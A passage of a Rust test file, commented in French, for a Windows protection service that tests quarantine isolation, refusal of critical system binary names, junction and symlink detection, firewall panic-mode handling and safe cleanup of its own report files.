    assert_eq!(d(r"C:\Users\a\d\x.exe", &Ok(Some(r"\\?\C:\Users\b\x.exe".into())), w), Detournee(r"C:\Users\b\x.exe".into()), "autre programme");
    assert!(matches!(d(r"C:\Users\a\x.exe", &Ok(Some("(lien)".into())), w), Detournee(_)), "lien en dernier élément");
    // Sur disque : isolé, puis le dossier remplacé par une jonction
    let r = std::env::temp_dir().join(format!("d4t-isov-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&r);
    std::fs::create_dir_all(r.join("d")).unwrap();
    // Nom absent de Windows : un nom de Windows est refusé dès l'isolation (audit de #119, S119-03)
    std::fs::write(r.join("d").join("outil-d4t.exe"), b"x").unwrap();
    let cible = c(&r.join("d").join("outil-d4t.exe").to_string_lossy()).unwrap();
    assert_eq!(crate::reponse::verifier_isolation(&cible), Valable);
    std::fs::remove_dir_all(r.join("d")).unwrap();
    // Dossier parent absent : illisible, la règle reste (relecture de #119, R3)
    assert_eq!(crate::reponse::verifier_isolation(&cible), Illisible);
    jonction(&r.join("d"), std::path::Path::new(&crate::natif::dossier_systeme()));
    // Le dossier devenu jonction est vu sans être suivi (audit de #118, S118-03)
    assert!(matches!(crate::reponse::verifier_isolation(&cible), Detournee(v) if v.ends_with("(lien)")));
    let _ = std::fs::remove_dir(r.join("d"));
    let _ = std::fs::remove_dir_all(&r);
    assert!(matches!(crate::reponse::verifier_isolation(r"\\serveur\p\x.exe"), Detournee(_)), "jamais ouvert");
    let a = crate::moniteur::alerte_isolation_detournee(r"C:\a\x.exe", r"C:\Windows\System32\x.exe");
    assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("REP-004", "Critique"));
    assert!(a.raisons.contains("System32") && a.raisons.contains("jamais levées automatiquement") && !a.raisons.contains("  "), "{}", a.raisons);
}

/// Relecture de #118, R2 : une lecture recouverte par une commande du mode panique n'est pas publiée
#[test]
fn panique_lecture_recouverte_non_publiee() {
    use crate::reponse::lecture_publiable as p;
    assert!(p(4, 4, false));
    assert!(!p(4, 4, true), "commande en cours");
    assert!(!p(4, 5, false), "commande commencée pendant la lecture");
    assert!(!p(4, 6, false), "commande commencée et finie pendant la lecture");
}

/// Démarrage du service : état provisoire tiré du drapeau seul
#[test]
fn panique_etat_provisoire_au_demarrage() {
    use crate::reponse::{etat_provisoire as e, EtatPanique::*};
    assert_eq!(e(true), Incertaine, "drapeau sans lecture des règles : jamais « active »");
    assert_eq!(e(false), Inactive);
}

/// Audit de #118 : nom d'un binaire critique hors de Windows refusé ; dossier parent devenu lien, détourné sans l'ouvrir
#[test]
fn isolation_nom_critique_et_parent_lien() {
    use crate::reponse::{isolation_permise as p, verifier_isolation, EtatIsolation::*};
    let w = r"C:\Windows";
    for n in ["svchost.exe", "LSASS.EXE", "explorer.exe", "csrss.exe", "winlogon.exe"] {
        let e = p(&format!(r"\\?\C:\Users\a\d\{n}"), w).unwrap_err();
        assert!(e.contains("programme critique") && e.contains("quarantaine"), "{n} : {e}");
    }
    assert!(p(r"\\?\C:\Users\a\d\svchost2.exe", w).is_ok(), "nom voisin accepté");
    assert!(p(r"\\?\C:\Users\a\svchost.exe\outil.exe", w).is_ok(), "seul le nom du fichier compte");
    let r = std::env::temp_dir().join(format!("d4t-isop-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&r);
    std::fs::create_dir_all(r.join("d")).unwrap();
    std::fs::write(r.join("d").join("x.exe"), b"x").unwrap();
    let cible = crate::reponse::chemin_final_a_isoler(&r.join("d").join("x.exe").to_string_lossy()).unwrap();
    assert_eq!(verifier_isolation(&cible), Valable);
    std::fs::remove_dir_all(r.join("d")).unwrap();
    // Le dossier remplacé par une jonction vers un dossier qui contient un x.exe : détourné sur le lien, sans le suivre
    std::fs::create_dir_all(r.join("ailleurs")).unwrap();
    std::fs::write(r.join("ailleurs").join("x.exe"), b"y").unwrap();
    jonction(&r.join("d"), &r.join("ailleurs"));
    match verifier_isolation(&cible) {
        Detournee(v) => assert!(crate::natif::meme_chemin(v.trim_end_matches(" (lien)"), &crate::natif::forme_longue(&r.join("d")).to_string_lossy()), "{v}"),
        e => panic!("{e:?}"),
    }
    let _ = std::fs::remove_dir(r.join("d"));
    // Dossier parent absent : illisible, la règle reste (relecture de #119, R3)
    assert_eq!(verifier_isolation(&cible), Illisible);
    // Un dossier plus haut devenu lien : vu aussi, c'est lui qui est nommé (le plus proche de la racine)
    let g = r.join("g");
    std::fs::create_dir_all(g.join("a").join("b")).unwrap();
    std::fs::write(g.join("a").join("b").join("y.exe"), b"x").unwrap();
    let cible2 = crate::reponse::chemin_final_a_isoler(&g.join("a").join("b").join("y.exe").to_string_lossy()).unwrap();
    std::fs::rename(&g, r.join("g-vrai")).unwrap();
    jonction(&g, &r.join("g-vrai"));
    match verifier_isolation(&cible2) {
        Detournee(v) => assert!(crate::natif::meme_chemin(v.trim_end_matches(" (lien)"), &crate::natif::forme_longue(&g).to_string_lossy()), "{v}"),
        e => panic!("{e:?}"),
    }
    let _ = std::fs::remove_dir(&g);
    let _ = std::fs::remove_dir_all(&r);
}

/// Relecture de #119 : B1 (premier relevé), R2 (seuls les liens comptent)
#[test]
fn panique_premier_releve_et_etiquettes_de_lien() {
    use crate::moniteur::{etat_avant_releve as a, panique_devenue_incertaine as d};
    use crate::reponse::{etiquette_lien as l, EtatPanique::*};
    assert!(d(a(true, Incertaine), Incertaine), "incertain hérité du démarrage : alerte au premier relevé");
    assert!(!d(a(false, Incertaine), Incertaine), "relevés suivants : une seule alerte");
    assert!(!d(a(true, Incertaine), Active) && !d(a(true, Inactive), Inactive));
    assert!(l(0xA000_0003) && l(0xA000_000C), "jonction, lien symbolique");
    assert!(l(0xA000_0027), "autre substitut de nom (bit 29)");
    for e in [0x9000_001Au32, 0x8000_0013, 0x8000_0017, 0] {
        assert!(!l(e), "{e:#x} : OneDrive, déduplication… ne sont pas des liens");
    }
    // Sur disque : la commande refuse un chemin dont un dossier est une jonction, sans la traverser
    let r = std::env::temp_dir().join(format!("d4t-iso119-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&r);
    std::fs::create_dir_all(r.join("vrai")).unwrap();
    std::fs::write(r.join("vrai").join("x.exe"), b"x").unwrap();
    jonction(&r.join("j"), &r.join("vrai"));
    let e = crate::reponse::chemin_final_a_isoler(&r.join("j").join("x.exe").to_string_lossy()).unwrap_err();
    assert!(e.contains("lien") && e.contains("chemin réel"), "{e}");
    let _ = std::fs::remove_dir(r.join("j"));
    let _ = std::fs::remove_dir_all(&r);
}

/// Audit de #119 : S119-01 (une seule descente par handles, aucun lien traversé) et S119-03 (noms de programmes de Windows)
#[test]
fn isolation_descente_par_handles_et_noms_de_windows() {
    use crate::natif::{ouvrir_sans_traverser_lien as o, ErreurOuverture as E};
    // Forme longue dès la racine : en production, le chemin passé à la descente est déjà un chemin final
    // (`chemin_final_a_isoler`), donc en noms longs. Sur un runner dont %TEMP% est en 8.3 (`C:\Users\RUNNER~1\…`),
    // un `temp_dir()` brut rendrait la racine courte et le détour `Detourne(p)` (qui reprend le chemin fourni)
    // ne correspondrait plus à `forme_longue(…)` : on développe donc la racine une fois pour toutes.
    let r = crate::natif::forme_longue(&std::env::temp_dir()).join(format!("d4t-iso613-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&r);
    std::fs::create_dir_all(r.join("a").join("b")).unwrap();
    std::fs::write(r.join("a").join("b").join("x.exe"), b"x").unwrap();
    let f = o(&r.join("a").join("b").join("x.exe"), 0x80).unwrap();
    assert!(crate::natif::meme_chemin(&crate::natif::chemin_final(&f).unwrap(), &crate::natif::forme_longue(&r.join("a").join("b").join("x.exe")).to_string_lossy()));
    drop(f);
    // Chemin relatif et « .. » : rendus absolus avant la descente
    assert!(o(&r.join("a").join("..").join("a").join("b").join("x.exe"), 0x80).is_ok());
    assert!(matches!(o(&r.join("a").join("b").join("absent.exe"), 0x80), Err(E::Absent)), "fichier seul absent");
    assert!(matches!(o(&r.join("absent").join("x.exe"), 0x80), Err(E::DossierAbsent(_))), "dossier absent : pas « absent »");
    assert!(matches!(o(&r.join("a").join("b"), 0x80), Err(E::Autre(m)) if m.starts_with("dossier :")), "un dossier n'est pas un programme");
    // Jonction plus haut : nommée, jamais traversée ; jonction en dernier élément : refusée
    jonction(&r.join("j"), &r.join("a"));
    match o(&r.join("j").join("b").join("x.exe"), 0x80) {
        Err(E::Detourne(p)) => assert!(crate::natif::meme_chemin(&p, &crate::natif::forme_longue(&r.join("j")).to_string_lossy()), "{p}"),
        e => panic!("{:?}", e.map(|_| ())),
    }
    jonction(&r.join("a").join("b").join("y.exe"), &r.join("a"));
    assert!(matches!(o(&r.join("a").join("b").join("y.exe"), 0x80), Err(E::Lien)), "jonction en dernier élément : lue, pas suivie");
    for x in [r"\\serveur\p\x.exe", r"\\.\pipe\x", r"\\?\UNC\serveur\p\x.exe"] {
        assert!(matches!(o(std::path::Path::new(x), 0x80), Err(E::Autre(m)) if m == "pas un lecteur local à lettre"), "{x} : jamais ouvert");
    }
    let _ = std::fs::remove_dir(r.join("a").join("b").join("y.exe"));
    let _ = std::fs::remove_dir(r.join("j"));
    let _ = std::fs::remove_dir_all(&r);
    // Relecture de #126, R2 : préfixe `\\?\` d'un chemin local accepté ; D1 : la revérification ne relit pas le chemin entier
    std::fs::create_dir_all(r.join("p")).unwrap();
    std::fs::write(r.join("p").join("x.exe"), b"x").unwrap();
    assert!(o(std::path::Path::new(&format!(r"\\?\{}", r.join("p").join("x.exe").display())), 0x80).is_ok(), "préfixe d'un chemin local");
    let _ = std::fs::remove_dir_all(&r);
    let src = include_str!("reponse.rs").replace("\r\n", "\n");
    let corps = &src[src.find("pub fn verifier_isolation").unwrap()..];
    let corps = &corps[..corps.find("\n}\n").unwrap()];
    assert!(!corps.contains("forme_longue(") && !corps.contains("ouvrir_sans_lien(") && corps.contains("ouvrir_sans_traverser_lien("), "D1");
    // S126-02 : seule une étiquette qui redirige est un lien, en dernier élément aussi
    use crate::natif::{element_descente as el, ElementDescente::*};
    assert_eq!(el(0x400, 0xA000_0003, true), Lien, "jonction");
    assert_eq!(el(0x400, 0xA000_000C, false), Lien, "lien symbolique");
    assert_eq!(el(0x400 | 0x20, 0x9000_601A, true), Suivre, "fichier OneDrive à la demande");
    assert_eq!(el(0x400 | 0x10, 0x9000_601A, false), Suivre, "dossier OneDrive");
    assert_eq!(el(0x400, 0x8000_0013, true), Suivre, "déduplication");
    assert_eq!(el(0x10, 0, true), Dossier);
    assert_eq!(el(0x10, 0, false), Suivre);
    assert_eq!(el(0, 0xA000_0003, true), Suivre, "étiquette sans l'attribut : ignorée");
    assert_eq!(el(0x400, 0x8000_001B, true), Lien, "alias d'exécution d'application en dernier élément");
    assert_eq!(el(0, 0x8000_001B, true), Suivre);
    // S119-03 : un nom présent dans Windows, System32 ou SysWOW64 est refusé, où que soit le programme
    use crate::reponse::nom_programme_windows as n;
    let w = crate::natif::dossier_windows();
    for nom in ["dllhost.exe", "RuntimeBroker.exe", "notepad.exe", "cmd.exe", "DLLHOST.EXE"] {
        assert!(n(nom, &w, |p| p.is_file()), "{nom}");
    }
    assert!(!n("outil-maison-d4t.exe", &w, |p| p.is_file()));
    assert!(!n("", &w, |_| true) && !n("x.exe", "", |_| true) && !n(r"..\x.exe", &w, |_| true), "entrées vides ou composées");
    let vus = std::cell::RefCell::new(Vec::new());
    n("x.exe", r"C:\Windows\", |p| { vus.borrow_mut().push(p.to_string_lossy().to_string()); false });
    assert_eq!(*vus.borrow(), [r"C:\Windows\x.exe", r"C:\Windows\System32\x.exe", r"C:\Windows\SysWOW64\x.exe"]);
    let d = std::env::temp_dir().join(format!("d4t-iso613n-{}", std::process::id()));
    std::fs::create_dir_all(&d).unwrap();
    std::fs::write(d.join("dllhost.exe"), b"x").unwrap();
    let e = crate::reponse::chemin_final_a_isoler(&d.join("dllhost.exe").to_string_lossy()).unwrap_err();
    assert!(e.contains("livré avec Windows") && e.contains("quarantaine"), "{e}");
    let _ = std::fs::remove_dir_all(&d);
}

/// Audit de #119 : isolation illisible plusieurs relevés de suite, dite une fois
#[test]
fn isolation_non_verifiable_alerte_une_fois() {
    use crate::moniteur::{alerte_isolation_non_verifiable as a, compter_illisible as c, RELEVES_ILLISIBLES as n};
    assert_eq!(c(0, true), (1, false));
    assert_eq!(c(n - 1, true), (n, true), "au 3e relevé illisible");
    assert_eq!(c(n, true), (n + 1, false), "une seule fois");
    assert_eq!(c(7, false), (0, false), "relu : remis à zéro");
    assert_eq!(c(u32::MAX, true).0, u32::MAX);
    let x = a(r"C:\a\x.exe");
    assert_eq!((x.regle.as_str(), x.niveau.as_str()), ("REP-004", "Alerte"));
    assert!(x.raisons.contains("non vérifiable") && x.raisons.contains("3 relevés de 5 min") && x.raisons.contains("gardées") && !x.raisons.contains("  "), "{}", x.raisons);
}

/// Audit de #116, S116-01 : au plus une relance par sorte et par heure, les retenues partent avec la suivante
#[test]
fn relances_plafonnees_par_sorte_et_par_heure() {
    use crate::politique::{intervalle_relances, Historique, Plafond, Sorte::*};
    let mut h = Historique::default();
    for i in 0..3u32 {
        h.ouvrir(SuspensionAuto, &format!("p{i}.exe"), Some(i + 1), Some(1), S0 + i as u64 * 60);
    }
    h.ouvrir(Panique, "poste", None, None, S0);
    let mut p = Plafond::default();
    // Échéances étalées d'une minute : la première part, les deux suivantes attendent l'heure
    let t1 = S0 + 7_200;
    let r = h.relances(t1);
    let e = p.plafonner(r, &h.actions.clone(), t1);
    assert_eq!(e.iter().filter(|(a, _)| a.sorte == SuspensionAuto).count(), 1);
    let e = { let r = h.relances(t1 + 60); p.plafonner(r, &h.actions.clone(), t1 + 60) };
    assert!(e.iter().all(|(a, _)| a.sorte != SuspensionAuto), "retenue pendant l'heure");
    let e = { let r = h.relances(t1 + 120); p.plafonner(r, &h.actions.clone(), t1 + 120) };
    assert!(e.is_empty());
    // Une heure après la première : les deux retenues partent ensemble
    let e = { let r = h.relances(t1 + 3_600); p.plafonner(r, &h.actions.clone(), t1 + 3_600) };
    assert_eq!(e.iter().filter(|(a, _)| a.sorte == SuspensionAuto).count(), 2, "retenues comptées, pas perdues");
    // Une autre sorte a sa propre fenêtre ; la panique (4 h) part à son heure
    let tp = S0 + 4 * 3_600;
    let e = { let r = h.relances(tp); p.plafonner(r, &h.actions.clone(), tp) };
    assert!(e.iter().any(|(a, _)| a.sorte == Panique));
    assert_eq!(intervalle_relances(Quarantaine), 86_400);
    assert_eq!(intervalle_relances(BlocageManuel), 86_400);
    assert_eq!(intervalle_relances(SuspensionAuto), 3_600);
    // Une même action retenue deux fois n'est comptée qu'une fois
    let mut p = Plafond::default();
    let mut h = Historique::default();
    h.ouvrir(Isolation, "a", None, None, S0);
    h.ouvrir(Isolation, "b", None, None, S0);
    let premiere = h.relances(S0 + 604_800);
    assert_eq!(p.plafonner(premiere, &h.actions.clone(), S0 + 604_800).len(), 2, "même tour : groupées");
    let mut x = h.actions[0].clone();
    x.relances = 9;
    let d = vec![(x.clone(), crate::politique::Effet::Relancer { niveau: "Alerte" }), (x, crate::politique::Effet::Relancer { niveau: "Alerte" })];
    assert!(p.plafonner(d, &h.actions.clone(), S0 + 604_860).is_empty());
    let e = p.plafonner(Vec::new(), &h.actions.clone(), S0 + 604_800 + 3_600);
    assert_eq!(e.len(), 1, "dédoublonnée");
    assert_eq!(e[0].0.relances, h.actions[0].relances, "version à jour du registre, pas la copie retenue");
    // D1 (relecture de #122) : retenue, puis close, puis fenêtre suivante : rien n'est émis
    let mut p = Plafond::default();
    let mut h = Historique::default();
    for i in 0..2u32 {
        h.ouvrir(SuspensionAuto, &format!("q{i}.exe"), Some(i + 1), Some(1), S0 + i as u64 * 60);
    }
    let r = h.relances(S0 + 7_200);
    assert_eq!(p.plafonner(r, &h.actions.clone(), S0 + 7_200).len(), 1);
    let r = h.relances(S0 + 7_260);
    assert!(p.plafonner(r, &h.actions.clone(), S0 + 7_260).is_empty(), "retenue");
    h.clore(&[SuspensionAuto], None, Some((2, 1)), crate::politique::EtatAction::Levee);
    let actives: Vec<_> = h.actions.iter().filter(|a| a.etat == crate::politique::EtatAction::Active).cloned().collect();
    assert!(p.plafonner(Vec::new(), &actives, S0 + 7_200 + 3_600).is_empty(), "action levée pendant l'attente : oubliée");
}

/// Audit de #117, S117-02 : lecture du pare-feu avec échéance, un seul fil en attente
#[test]
fn panique_lecture_avec_echeance() {
    let p = include_str!("politique.rs").replace("\r\n", "\n");
    assert!(p.contains("let a_emettre = PLAFOND.lock().unwrap_or_else(|p| p.into_inner()).plafonner(dues, &actives, t);\n        let mut alertes = regrouper_relances(&a_emettre, t);"), "S116-01 : plafond branché");
    assert!(p.contains("alertes.extend(plein.map(|texte| alerte_garde(&texte)));"), "S116-02 : registre plein dit");
    assert!(p.contains("let actives: Vec<ActionEnCours> = e.h.actions.iter().filter(|a| a.etat == EtatAction::Active).cloned().collect();"), "D1 : registre à jour");
    let r = include_str!("reponse.rs").replace("\r\n", "\n");
    assert!(r.contains("let lu = avec_echeance(&LECTURE_PANIQUE, std::time::Duration::from_secs(DELAI_LECTURE_PANIQUE), move || {"), "S117-02 : lecture à échéance");
    use crate::reponse::avec_echeance as e;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::time::Duration;
    static OCCUPE: AtomicBool = AtomicBool::new(false);
    assert_eq!(e(&OCCUPE, Duration::from_secs(5), || 7), Some(7));
    assert!(!OCCUPE.load(Ordering::SeqCst), "relâché après une lecture");
    let debut = std::time::Instant::now();
    assert_eq!(e(&OCCUPE, Duration::from_millis(100), || { std::thread::sleep(Duration::from_millis(3_000)); 1 }), None, "échéance");
    assert!(debut.elapsed() < Duration::from_millis(2_000), "l'appelant n'attend pas la fin");
    assert_eq!(e(&OCCUPE, Duration::from_secs(1), || 2), None, "lecture figée en cours : aucun nouveau fil");
    std::thread::sleep(Duration::from_millis(4_000));
    assert_eq!(e(&OCCUPE, Duration::from_secs(5), || 3), Some(3), "relâché à la fin de la lecture figée");
}

/// Audit de #122, S122-02 et S122-03 : pare-feu muet, une ligne par panne, rien conclu
#[test]
fn panique_pare_feu_muet() {
    use crate::reponse::transition_pare_feu as t;
    assert!(t(false, true).is_some_and(|l| l.contains("ne répond pas")));
    assert!(t(true, false).is_some_and(|l| l.contains("répond de nouveau")));
    assert_eq!(t(true, true), None, "une ligne par panne");
    assert_eq!(t(false, false), None);
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    assert!(m.contains("let lu = crate::reponse::rafraichir_etat_panique();") && m.contains("if let Some(apres) = lu {"), "S122-03 : seule une lecture réelle conclut");
    let bloc = &m[m.find("if let Some(apres) = lu {").unwrap()..];
    let fin = bloc.find("premier_releve = false;").unwrap();
    assert!(fin < bloc.find("let (non_suivies, non_clos)").unwrap(), "premier relevé quitté dans le bloc d'une lecture réelle");
    assert!(m.contains("if reponse::rafraichir_etat_panique() != Some(reponse::EtatPanique::Inactive) {"), "--nettoyer : muet, retrait tenté");
}

/// Audit de #122 : pare-feu muet dit après 5 min ; retrait du mode panique à échéance pendant la désinstallation
#[test]
fn pare_feu_muet_alerte_et_nettoyage_a_echeance() {
    use crate::moniteur::{alerte_pare_feu_muet as a, compter_suite as c, RELEVES_PARE_FEU_MUET as n};
    let mut k = 0;
    let mut alertes = 0;
    for _ in 0..25 {
        let (x, dire) = c(k, true, n);
        k = x;
        alertes += dire as u32;
    }
    assert_eq!(alertes, 1, "une fois par panne");
    assert_eq!(c(k, false, n), (0, false), "réponse : remis à zéro");
    assert_eq!(c(n - 1, true, n), (n, true));
    let x = a();
    assert_eq!((x.regle.as_str(), x.niveau.as_str()), ("REP-003", "Alerte"));
    assert!(x.raisons.contains("5 min") && x.raisons.contains("MpsSvc") && !x.raisons.contains("  "), "{}", x.raisons);
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    assert!(m.contains("let (n, alerter) = compter_suite(pare_feu_muet, lu.is_none(), RELEVES_PARE_FEU_MUET);\n                        pare_feu_muet = n;\n                        if alerter {\n                            m.lock().unwrap().ajouter_alerte_brute(alerte_pare_feu_muet(), None);"), "branché : compté, puis alerté");
    assert!(m.contains("match reponse::avec_echeance(&NETTOYAGE_PANIQUE, Duration::from_secs(30), move || execution::panique(&a, false, &[])) {"), "D6-7 : ce retrait ne bloque plus la désinstallation");
    assert!(m.contains("Some(Ok(_)) => println!(\"Mode panique désactivé.\"),"), "relecture de #123, R1 : succès seulement");
    // Relecture de #123, D1 : tous les appels au pare-feu de --nettoyer sont à échéance
    let net = &m[m.find("pub fn nettoyer() {").unwrap()..];
    let net = &net[..net.find("\n}\n").unwrap()];
    assert!(net.contains("match reponse::avec_echeance(&NETTOYAGE_REGLES, Duration::from_secs(60), move || {"), "règles à échéance");
    for appel in ["blocage::supprimer_regle(", "blocage::supprimer_groupe_detail(", "execution::panique("] {
        let i = net.find(appel).unwrap_or_else(|| panic!("{appel}"));
        assert!(net[..i].rfind("avec_echeance(").is_some(), "{appel} sous une échéance");
    }
    assert_eq!(net.matches("avec_echeance(").count(), 2);
    assert!(net.contains("compte_rendu_nettoyage(&texte);"), "audit de #124, S124-02 : compte rendu lisible");
    assert!(include_str!("blocage.rs").contains(".current_dir(crate::natif::dossier_systeme())"), "S124-01 : dossier courant");
    // PR 6.12 : les PowerShell de règles du service sont suivis et attendus à l'arrêt
    assert!(include_str!("api.rs").contains("crate::blocage::powershell_regles(\"api\", &script);"), "API suivie");
    assert!(include_str!("capture.rs").contains("crate::blocage::powershell_regles(\"capture\", &script);"), "capture suivie");
    let principal = include_str!("main.rs").replace("\r\n", "\n");
    // Dernier « arrêté » : le premier est celui de l'attente d'une racine sûre (C-1), avant tout PowerShell de règles
    let (attente, arrete) = (principal.find("crate::blocage::REGLES_SERVICE.arreter(Duration::from_secs(15))").unwrap(), principal.rfind("statut(ServiceState::Stopped").unwrap());
    assert!(attente < arrete, "attendus avant de se dire arrêté");
    assert!(principal.contains("let n = crate::blocage::terminer_powershell_regles();") && principal.contains("natif::compte_rendu_systeme(\"deR4Tizer-arret\", &texte);"), "R1 : dépassement, arrêtés et dit");
    assert!(principal.contains("wait_hint: Duration::from_secs(30), ..statut(ServiceState::StopPending"), "R2 : délai annoncé");
    let b = include_str!("blocage.rs").replace("\r\n", "\n");
    assert!(b.contains("PIDS_REGLES.lock().unwrap_or_else(|p| p.into_inner()).push(pid);"), "R1 : seuls les PowerShell de règles, par PID");
    // S125-02 : le PID sort du suivi avant que le handle soit lâché, et l'arrêt tient le verrou jusqu'au bout
    let retrait = b.find(".retain(|p| *p != pid);").unwrap();
    assert!(retrait < b.find("drop(enfant);").unwrap() && !b.contains("wait_with_output"), "S125-02 : handle tenu jusqu'au retrait");
    let arret = &b[b.find("pub fn terminer_powershell_regles").unwrap()..];
    let arret = &arret[..arret.find("\n}\n").unwrap()];
    assert!(arret.contains("let pids = PIDS_REGLES.lock()") && !arret.contains(".clone()"), "S125-02 : verrou tenu pendant l'arrêt");
    assert!(principal.contains("natif::compte_rendu_systeme(\"deR4Tizer-desinstallation\", &texte);"), "R2 : --supprimer-donnees aussi");
}

/// Relecture de #125, R1 : un PowerShell de règles en cours est arrêté par son PID, et lui seul est compté
#[test]
fn powershell_regles_arretes_par_pid() {
    use std::time::{Duration, Instant};
    let debut = Instant::now();
    let fil = std::thread::spawn(|| crate::blocage::powershell_regles("essai", "Start-Sleep -Seconds 60"));
    let mut n = 0;
    while n == 0 && debut.elapsed() < Duration::from_secs(20) {
        std::thread::sleep(Duration::from_millis(100));
        n = crate::blocage::terminer_powershell_regles();
    }
    assert_eq!(n, 1, "le PowerShell suivi est arrêté");
    fil.join().unwrap();
    assert!(debut.elapsed() < Duration::from_secs(40), "arrêté, pas attendu jusqu'au bout");
    assert!(crate::blocage::pids_regles_suivis().is_empty(), "plus suivi une fois terminé : son PID peut être redonné");
    assert_eq!(crate::blocage::terminer_powershell_regles(), 0);
}

/// PR 6.12 : suivi des PowerShell de règles, texte du retrait, compte rendu à nom unique
#[test]
fn regles_service_suivies_et_compte_rendu() {
    use crate::blocage::{restantes, SuiviRegles};
    use std::time::Duration;
    static S: SuiviRegles = SuiviRegles::new();
    assert_eq!(S.executer(|| 4), Some(4));
    // Un PowerShell en cours retarde l'arrêt ; ensuite plus rien ne démarre
    let fil = std::thread::spawn(|| S.executer(|| std::thread::sleep(Duration::from_millis(600))));
    std::thread::sleep(Duration::from_millis(100));
    let debut = std::time::Instant::now();
    assert!(S.arreter(Duration::from_secs(5)));
    assert!(debut.elapsed() >= Duration::from_millis(300), "attendu");
    assert!(fil.join().unwrap().is_some());
    assert_eq!(S.executer(|| 1), None, "après l'arrêt, rien ne démarre");
    static L: SuiviRegles = SuiviRegles::new();
    let _f = std::thread::spawn(|| L.executer(|| std::thread::sleep(Duration::from_millis(1_500))));
    std::thread::sleep(Duration::from_millis(100));
    assert!(!L.arreter(Duration::from_millis(200)), "échéance dépassée : dit");
    assert_eq!(restantes("\r\n3\r\n"), Some(3));
    assert_eq!(restantes("0"), Some(0));
    assert_eq!(restantes("erreur"), None);
    assert_eq!(restantes(""), None);
    use crate::moniteur::texte_retrait_regles as t;
    assert!(t(2, &(Some(0), String::new(), Some(0))).starts_with("Règles de pare-feu supprimées : 2 (et"));
    let x = t(1, &(Some(1), "Accès refusé\r\n".into(), Some(3)));
    assert!(x.contains("code 1") && x.contains("3 règle(s) restée(s)") && x.contains("erreur : Accès refusé") && x.contains("à la main"), "{x}");
    assert!(t(0, &(None, String::new(), None)).contains("code inconnu, ? règle(s)"));
    // Compte rendu : un nouveau nom à chaque fois, avec une partie aléatoire (S125-01)
    let (p1, p2) = (crate::natif::compte_rendu_systeme("d4t-essai-cr", "contenu"), crate::natif::compte_rendu_systeme("d4t-essai-cr", "contenu"));
    if let (Some(a), Some(b)) = (&p1, &p2) {
        assert_ne!(a, b, "deux noms différents dans la même seconde");
        assert_eq!(std::fs::read_to_string(a).unwrap(), "contenu");
        let nom = a.file_name().unwrap().to_string_lossy().to_string();
        let alea = nom.trim_end_matches(".txt").rsplit('-').nth(1).unwrap();
        assert!(alea.len() == 16 && alea.chars().all(|c| c.is_ascii_hexdigit()), "{nom}");
    }
    for p in [p1, p2].into_iter().flatten() {
        let _ = std::fs::remove_file(p);
    }
}

/// Audit du 2026-11-23, A-6-4 : la désinstallation retire de %SystemRoot%\Temp les comptes rendus laissés par deR4Tizer,
/// les seuls à lui : nom exact de ses comptes rendus, fichier ordinaire, propriétaire SYSTEM lu, un seul lien physique.
/// Un compte standard peut créer des fichiers dans ce dossier : un nom posé d'avance (son propriétaire), un lien ou un
/// lien dur ne sont jamais supprimés. La suppression réelle (SYSTEM) se vérifie en CI et en VM : ce test n'en lance
/// aucune sur le poste
#[test]
fn a64_comptes_rendus_temp_retires_seulement_a_nous() {
    use crate::natif::{compte_rendu_a_retirer as retirer, nom_compte_rendu_systeme as nom};
    for n in ["deR4Tizer-nettoyage-20261123101500-4242-0123456789abcdef-0.txt", "deR4Tizer-protection-20261123-1-ffffffffffffffff-4.txt",
        "deR4Tizer-arret-1-2-0000000000000000-2.txt", "deR4Tizer-desinstallation-20261123101500-4242-0123456789ABCDEF-1.txt"] {
        assert!(nom(n), "{n}");
    }
    for n in ["deR4Tizer-nettoyage.txt", "deR4Tizer-autre-20261123-1-0123456789abcdef-0.txt", "deR4Tizer-nettoyage-2026-1-0123456789abcdef-5.txt",
        "deR4Tizer-nettoyage-2026-1-0123456789abcde-0.txt", "deR4Tizer-nettoyage-2026-1-0123456789abcdeg-0.txt", "deR4Tizer-nettoyage-2026-1-0123456789abcdef-0.txt.exe",
        "deR4Tizer-nettoyage-2026-x-0123456789abcdef-0.txt", "deR4Tizer-nettoyage--1-0123456789abcdef-0.txt", "d4t-essai-cr-1-2-0123456789abcdef-0.txt",
        "deR4Tizer-nettoyage-2026-1-0123456789abcdef-0-x.txt", "", "deR4Tizer-é-1-2-0123456789abcdef-0.txt"] {
        assert!(!nom(n), "{n}");
    }
    let sy = crate::protection::SID_SYSTEME;
    let vieux = Some(std::time::Duration::from_secs(2 * 3600));
    assert!(retirer(true, false, Some(sy), Some(1), vieux));
    assert!(!retirer(false, false, Some(sy), Some(1), vieux), "autre nom");
    assert!(!retirer(true, true, Some(sy), Some(1), vieux), "lien");
    assert!(!retirer(true, false, Some("S-1-5-21-1-2-3-1001"), Some(1), vieux), "posé d'avance par un compte standard");
    assert!(!retirer(true, false, Some(crate::protection::SID_ADMINISTRATEURS), Some(1), vieux), "SYSTEM seul écrit ces comptes rendus");
    assert!(!retirer(true, false, None, Some(1), vieux), "propriétaire illisible");
    assert!(!retirer(true, false, Some(sy), Some(2), vieux) && !retirer(true, false, Some(sy), None, vieux), "lien dur ou nombre illisible");
    // Prérelecture de #301, D1 : le compte rendu « deR4Tizer-arret » de CETTE désinstallation (écrit pendant l'arrêt du
    // service, quelques secondes avant --nettoyer) n'est pas retiré ; âge illisible ou date future : gardé
    assert!(!retirer(true, false, Some(sy), Some(1), Some(std::time::Duration::from_secs(20))), "écrit pendant l'arrêt du service");
    assert!(!retirer(true, false, Some(sy), Some(1), Some(crate::natif::AGE_COMPTE_RENDU_RETIRE - std::time::Duration::from_secs(1))));
    assert!(retirer(true, false, Some(sy), Some(1), Some(crate::natif::AGE_COMPTE_RENDU_RETIRE)));
    assert!(!retirer(true, false, Some(sy), Some(1), None), "âge illisible");
    let n = include_str!("natif.rs").replace("\r\n", "\n");
    assert!(n.contains("let age = f.metadata().and_then(|m| m.created()).ok()"), "création lue sur le handle ouvert");
    // Les noms que compte_rendu_systeme écrit vraiment sont reconnus (écrit puis supprimé par ce test, propriétaire : le
    // compte du test, donc jamais « à retirer »)
